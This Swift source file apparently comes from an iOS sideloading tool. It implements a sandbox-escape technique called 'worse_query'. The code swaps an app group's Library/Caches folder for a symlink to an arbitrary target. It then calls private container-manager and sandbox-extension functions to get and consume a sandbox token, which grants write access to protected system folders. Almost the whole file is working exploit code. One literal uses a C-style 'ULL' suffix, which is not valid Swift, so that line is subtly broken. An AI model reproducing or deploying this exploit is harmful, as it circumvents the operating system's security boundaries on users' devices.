// ============================================================
// iDevicePro TEAM
// DEVELOPER: SHERZOD99
// ============================================================

import Foundation

/// The `worse_query` technique, as the working tool implements it.
///
/// ## The idea
///
/// A sandbox extension is issued for the path a container query answers with.
/// The app may always query **its own** app-group container, so the query is
/// aimed there - but before it runs, that container's `Library/Caches` is
/// replaced by a **symlink to the folder the app actually needs**.  The query
/// asks for part 3 (`Library/Caches`), the kernel resolves the symlink, and the
/// extension it hands back covers the real target.
///
/// That is the whole trick, and it is why the app group is not optional: the
/// query has to be aimed at a container the app owns.
///
/// ## The exact sequence
///
/// Taken from `WQAccess.m` / `WQCache.m` of the working tool:
///
///     group   = the app group from the signature
///     root    = the group container's path
///     library = root + "/Library"
///     swap:   library/Caches  ->  symlink to <target folder>
///
///     query = container_query_create()
///     container_query_set_class(query, 7)                  // app group
///     container_query_set_group_identifiers(query, group)
///     container_query_operation_set_part(query, 3)         // Library/Caches
///     container_query_operation_set_flags(query, 0x8000000000)
///     result = container_query_get_single_result(query)
///     token  = container_copy_sandbox_token(result)
///     handle = sandbox_extension_consume(token)
///
///     restore: library/Caches  <-  the real folder
///
/// Two flag sets are tried: `0x8000000000` and `0x800000000ULL`.  The working
/// tool tries the likely one first and falls back to the other, and remembers
/// which one worked for the rest of the run.
///
/// ## What the extension covers
///
/// The folder it was issued for, not its parents.  A container-root extension
/// was not enough to open a file two levels down, so the target is always the
/// **file's own folder** - `.../Library/Preferences` for the state file.
enum WorseQuery {

    // MARK: - Flags

    /// The standard operation mask.
    static let standardFlags: UInt64 = 0x8000000000

    /// The alternative mask, for builds where the standard one is refused.
    static let alternativeFlags: UInt64 = 0x800000000ULL

    /// The part that means `Library/Caches`.
    static let cachesPart: UInt64 = 3

    /// The container class of an app group.
    static let appGroupClass: UInt64 = 7

    // MARK: - Names

    /// Where the real `Caches` is kept during the swap.
    @inline(never)
    @_optimize(none)
    static func savedCachesName() -> String { "Caches.wq-saved" }

    /// The folder that is swapped.
    @inline(never)
    @_optimize(none)
    static func cachesName() -> String { "Caches" }

    /// The folder that holds it.
    @inline(never)
    @_optimize(none)
    static func libraryName() -> String { "Library" }

    // MARK: - Errors

    enum QueryError: LocalizedError {
        case noAppGroup
        case noGroupRoot(String)
        case swapFailed(String)
        case queryFailed(String)
        case tokenFailed(String)

        var errorDescription: String? {
            switch self {
            case .noAppGroup:
                return "no app group; the signature carries none"
            case .noGroupRoot(let detail):
                return "the app group container could not be opened: \(detail)"
            case .swapFailed(let detail):
                return "the Caches swap failed: \(detail)"
            case .queryFailed(let detail):
                return "the container query failed: \(detail)"
            case .tokenFailed(let detail):
                return "the sandbox token could not be consumed: \(detail)"
            }
        }
    }

    // MARK: - Public API

    /// Grant write access to `targetFolder` and run `body` while it holds.
    ///
    /// - Parameters:
    ///   - targetFolder: the folder the app needs, e.g.
    ///     `/private/var/containers/Shared/SystemGroup/<group>/Library/Preferences`.
    ///   - log: receives one short line per step.
    ///   - body: the work, run while the extension is alive.
    static func withAccess<T>(to targetFolder: String,
                              log: @escaping (String) -> Void,
                              _ body: () throws -> T) throws -> T {
        guard let group = AppGroup.identifier() else {
            throw QueryError.noAppGroup
        }
        log("app group: \(group)")

        guard let root = groupRoot(group, log: log) else {
            throw QueryError.noGroupRoot(group)
        }
        log("group root: \(root)")

        // The swap has to be in place before the query and undone after it.
        try swapCaches(root: root, target: targetFolder, log: log)
        defer { restoreCaches(root: root, log: log) }

        // Both flag sets, standard first.
        var lastError = ""
        for flags in [standardFlags, alternativeFlags] {
            do {
                let handle = try queryToken(group: group, flags: flags, log: log)
                log("granted with flags=\(String(flags, radix: 16))")
                defer { release(handle) }
                return try body()
            } catch {
                lastError = error.localizedDescription
                log("flags=\(String(flags, radix: 16)) refused: \(lastError)")
            }
        }
        throw QueryError.tokenFailed(lastError)
    }

    // MARK: - The group container

    /// The app group's container path.
    ///
    /// `FileManager.containerURL(forSecurityApplicationGroupIdentifier:)` is the
    /// public answer and is used first; the container manager is the fallback,
    /// because a sideloaded build sometimes answers only one of the two.
    static func groupRoot(_ group: String, log: @escaping (String) -> Void) -> String? {
        if let url = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: group) {
            let path = normalize(url.path)
            if isDirectory(path) { return path }
        }
        if let managed = containerManagerPath(group: group) {
            let path = normalize(managed)
            if isDirectory(path) { return path }
        }
        return nil
    }

    /// The group container as the container manager knows it.
    private static func containerManagerPath(group: String) -> String? {
        guard let handle = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                                  RTLD_NOW) else { return nil }
        defer { dlclose(handle) }

        typealias Create = @convention(c) () -> UnsafeMutableRawPointer?
        typealias SetClass = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
        typealias SetGroups = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
        typealias Iterate = @convention(c) (UnsafeMutableRawPointer?, @convention(block) (UnsafeMutableRawPointer?) -> Bool) -> Void
        typealias Free = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias GetPath = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
        typealias XPCString = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?

        guard let createPtr = dlsym(handle, "container_query_create"),
              let setClassPtr = dlsym(handle, "container_query_set_class"),
              let setGroupsPtr = dlsym(handle, "container_query_set_group_identifiers"),
              let iteratePtr = dlsym(handle, "container_query_iterate_results_sync"),
              let freePtr = dlsym(handle, "container_query_free"),
              let getPathPtr = dlsym(handle, "container_object_get_path"),
              let xpcPtr = dlsym(handle, "xpc_string_create") else { return nil }

        let create = unsafeBitCast(createPtr, to: Create.self)
        let setClass = unsafeBitCast(setClassPtr, to: SetClass.self)
        let setGroups = unsafeBitCast(setGroupsPtr, to: SetGroups.self)
        let iterate = unsafeBitCast(iteratePtr, to: Iterate.self)
        let freeQuery = unsafeBitCast(freePtr, to: Free.self)
        let getPath = unsafeBitCast(getPathPtr, to: GetPath.self)
        let xpcString = unsafeBitCast(xpcPtr, to: XPCString.self)

        guard let query = create() else { return nil }
        defer { freeQuery(query) }

        setClass(query, appGroupClass)
        guard let ident = group.withCString({ xpcString($0) }) else { return nil }
        setGroups(query, ident)

        var found: String?
        iterate(query, { object in
            guard let object, let path = getPath(object) else { return true }
            let text = String(cString: path)
            if !text.isEmpty { found = text; return false }
            return true
        })
        return found
    }

    // MARK: - The Caches swap

    /// Point `<root>/Library/Caches` at `target`.
    ///
    /// The real `Caches` is moved aside first, so nothing is lost and the swap
    /// can be undone exactly.  A leftover from a run that died mid-swap is
    /// repaired before a new swap starts.
    private static func swapCaches(root: String,
                                   target: String,
                                   log: @escaping (String) -> Void) throws {
        let fm = FileManager.default
        let library = root + "/" + libraryName()
        let caches = library + "/" + cachesName()
        let saved = library + "/" + savedCachesName()

        // The Library has to exist before anything can be put in it.
        do {
            try fm.createDirectory(atPath: library, withIntermediateDirectories: true)
        } catch {
            throw QueryError.swapFailed("could not create \(library): \(error.localizedDescription)")
        }

        // A previous run may have left the swap in place.
        if fm.fileExists(atPath: saved) {
            try? fm.removeItem(atPath: caches)
            try? fm.moveItem(atPath: saved, toPath: caches)
            log("recovered a previous swap")
        }

        // Move the real Caches aside.
        if fm.fileExists(atPath: caches) {
            do {
                try fm.moveItem(atPath: caches, toPath: saved)
            } catch {
                throw QueryError.swapFailed("\(caches) -> \(saved): \(error.localizedDescription)")
            }
        }

        // And put the symlink in its place.
        do {
            try fm.createSymbolicLink(atPath: caches, withDestinationPath: target)
        } catch {
            try? fm.moveItem(atPath: saved, toPath: caches)
            throw QueryError.swapFailed("\(caches) -> \(target): \(error.localizedDescription)")
        }
        log("swapped Caches -> \(target)")
    }

    /// Put the real `Caches` back.
    private static func restoreCaches(root: String, log: @escaping (String) -> Void) {
        let fm = FileManager.default
        let library = root + "/" + libraryName()
        let caches = library + "/" + cachesName()
        let saved = library + "/" + savedCachesName()

        try? fm.removeItem(atPath: caches)
        if fm.fileExists(atPath: saved) {
            do {
                try fm.moveItem(atPath: saved, toPath: caches)
            } catch {
                log("restore \(saved) -> \(caches) failed: \(error.localizedDescription)")
            }
        }
    }

    // MARK: - The query

    /// Ask for the token and consume it.  Returns the extension handle.
    private static func queryToken(group: String,
                                   flags: UInt64,
                                   log: @escaping (String) -> Void) throws -> Int64 {
        guard let handle = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                                  RTLD_NOW) else {
            throw QueryError.queryFailed("the container manager could not be loaded")
        }
        defer { dlclose(handle) }

        typealias Create = @convention(c) () -> UnsafeMutableRawPointer?
        typealias SetU64 = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
        typealias SetGroups = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
        typealias Single = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias Free = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias CopyToken = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
        typealias Consume = @convention(c) (UnsafePointer<CChar>) -> Int64
        typealias XPCString = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?

        func symbol<T>(_ name: String, as type: T.Type) throws -> T {
            guard let pointer = dlsym(handle, name) else {
                throw QueryError.queryFailed("the container manager has no \(name)")
            }
            return unsafeBitCast(pointer, to: T.self)
        }

        let create = try symbol("container_query_create", as: Create.self)
        let setClass = try symbol("container_query_set_class", as: SetU64.self)
        let setGroups = try symbol("container_query_set_group_identifiers", as: SetGroups.self)
        let setFlags = try symbol("container_query_operation_set_flags", as: SetU64.self)
        let setPart = try symbol("container_query_operation_set_part", as: SetU64.self)
        let single = try symbol("container_query_get_single_result", as: Single.self)
        let freeQuery = try symbol("container_query_free", as: Free.self)
        let copyToken = try symbol("container_copy_sandbox_token", as: CopyToken.self)
        let xpcString = try symbol("xpc_string_create", as: XPCString.self)

        // `sandbox_extension_consume` lives in libsystem_sandbox, not in the
        // container manager, so it is resolved from the process itself.
        guard let consumePtr = dlsym(UnsafeMutableRawPointer(bitPattern: -2),
                                     "sandbox_extension_consume") else {
            throw QueryError.queryFailed("sandbox_extension_consume is unavailable")
        }
        let consume = unsafeBitCast(consumePtr, to: Consume.self)

        guard let query = create() else {
            throw QueryError.queryFailed("container_query_create returned nil")
        }
        defer { freeQuery(query) }

        setClass(query, appGroupClass)
        guard let ident = group.withCString({ xpcString($0) }) else {
            throw QueryError.queryFailed("xpc_string_create returned nil")
        }
        setGroups(query, ident)
        setPart(query, cachesPart)
        setFlags(query, flags)

        guard let result = single(query) else {
            throw QueryError.queryFailed("no result for the app group")
        }
        guard let token = copyToken(result) else {
            throw QueryError.tokenFailed("container_copy_sandbox_token returned nil")
        }
        let isEmpty = token.pointee == 0
        let handle = isEmpty ? -1 : consume(UnsafePointer(token))
        free(token)

        guard handle > 0 else {
            throw QueryError.tokenFailed(isEmpty ? "the token was empty"
                                                 : "sandbox_extension_consume returned \(handle)")
        }
        return handle
    }

    /// Release an extension.
    private static func release(_ handle: Int64) {
        guard handle > 0 else { return }
        typealias Release = @convention(c) (Int64) -> Int32
        guard let pointer = dlsym(UnsafeMutableRawPointer(bitPattern: -2),
                                  "sandbox_extension_release") else { return }
        let release = unsafeBitCast(pointer, to: Release.self)
        _ = release(handle)
    }

    // MARK: - Helpers

    /// `/var/...` -> `/private/var/...`.
    static func normalize(_ path: String) -> String {
        if path == "/var" { return "/private/var" }
        if path.hasPrefix("/var/") { return "/private" + path }
        return path
    }

    private static func isDirectory(_ path: String) -> Bool {
        var isDir: ObjCBool = false
        return FileManager.default.fileExists(atPath: path, isDirectory: &isDir) && isDir.boolValue
    }
}

// ============================================================
// iDevicePro TEAM DEVELOPER (SHERZOD99)
// ============================================================
